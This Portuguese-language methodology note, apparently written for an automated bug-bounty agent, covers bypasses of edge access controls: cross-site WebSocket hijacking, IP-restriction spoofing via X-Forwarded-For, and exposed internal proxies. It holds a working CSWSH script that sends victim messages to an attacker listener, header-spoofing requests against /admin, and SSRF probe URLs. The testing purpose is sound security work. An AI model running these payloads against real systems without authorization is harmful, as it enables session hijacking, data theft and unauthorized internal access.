---
title: Access Control — WebSocket, Origin e bypass de controles de borda
tags: [access, websocket, cswsh, origin, x-forwarded-for, ip-restriction, sop, cache, bypass]
upstream: hexbrainai.com (HackerOne #535436 Grammarly CSWSH, #1224089 Acronis XFF, #761726 Keybase SOP cache, #2967634 Reddit proxy, #692252 GitLab search)
---

# Access Control — WebSocket, Origin e bypass de controles de borda

> Controles de borda (Origin, IP allowlist, SOP) são fáceis de contornar quando
> o backend confia no que o cliente envia. Aqui: CSWSH (WebSocket sem checagem de
> Origin), IP restriction via `X-Forwarded-For`, e bypass de SOP/proxy.

## Quando usar

- O app usa **WebSocket** (`ws://`/`wss://`, socket.io, SignalR).
- Restrições de **IP**/rede ("só do escritório"), proxies internos.
- Controles que dependem de headers (`Origin`, `X-Forwarded-For`,
  `X-Real-IP`).

## 1. CSWSH (Cross-Site WebSocket Hijacking)

Grammarly #535436: o servidor **não checava `Origin`** no handshake → uma página
do atacante abria `wss://alvo` com os cookies da vítima e conversava em duas vias.

```html
<script>
const ws = new WebSocket('wss://ALVO/socket');
ws.onmessage = e => new Image().src = 'https://LISTENER/rce93471?d=' + btoa(e.data);
ws.onopen = () => ws.send('{"action":"list"}');
</script>
```

Teste: conecte ao `wss` a partir de uma Origin diferente e veja se o servidor
aceita (não retorna 403 no handshake). Ver `hunt-websocket`.

## 2. IP restriction via `X-Forwarded-For`

Acronis #1224089: a restrição de IP era bypassada com `X-Forwarded-For` (o backend
confiava no header do cliente).

```http
GET /admin HTTP/1.1
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
```

Teste as variantes (`X-Forwarded-For`, `X-Real-IP`, `X-Client-IP`,
`Forwarded`, `X-Forwarded-Host`).

## 3. SOP bypass / proxy interno

Keybase #761726: bypass de SOP usando **cache do browser**. Reddit #2967634:
**proxy exposto** dava acesso a domínios internos do Reddit.

Padrão: um proxy/endpoint interno (sem auth) que busca URLs → SSRF/proxy interno.
Teste: `?url=http://interno.reddit.com`, `/proxy?target=...`.

## 4. Busca agregada como bypass

GitLab #692252 (também em `access-bola-e-idor-objeto`): a busca de grupo
retornava dados privados — um "controle" (privacidade do projeto) contornado por
uma feature agregada. Sempre teste features de **busca/export/agregação** contra
recursos privados.

## 5. Confirmar

| Prova | Como |
|---|---|
| CSWSH | mensagem de B recebida no seu listener |
| XFF | acesso a rota "interna" a partir do seu IP |
| proxy | conteúdo interno (domínio interno) retornado |
| busca | dado privado de projeto de B |

## Evidência mínima (`record_finding`)

- `controle` (Origin/IP/SOP) + o header/URL usado para burlar.
- `evidence`: para CSWSH, a mensagem no listener; para XFF, a resposta da rota
  interna; para proxy, conteúdo de domínio interno.
- `control_evidence`: a mesma requisição **sem** o header de bypass (deve ser
  negada) ou com Origin legítimo.
- `impact`: dado/ação alcançada.

## Cobertura (`record_coverage`)

- `cswsh` — Origin checado no handshake?
- `xff` — IP restriction bypassada?
- `proxy` — proxy interno exposto?
- `busca` — feature agregada vaza privado?
- `impacto` — dado/ação.

## Falsos positivos e kill signals

- Handshake retorna 403 para Origin diferente.
- `X-Forwarded-For` ignorado (backend usa IP real / `trust proxy` correto).
- Proxy exige auth ou allowlist de destinos.
- Busca retorna só itens públicos.
- Mensagem recebida é só "conectado" (sem dado).

## Orçamento e parada

- Teste Origin no handshake antes de montar o exploit completo.
- Para XFF, 2–3 variantes de header bastam.
- Prove com dado de B controlado; não acesse sistemas internos reais além do
  mínimo.
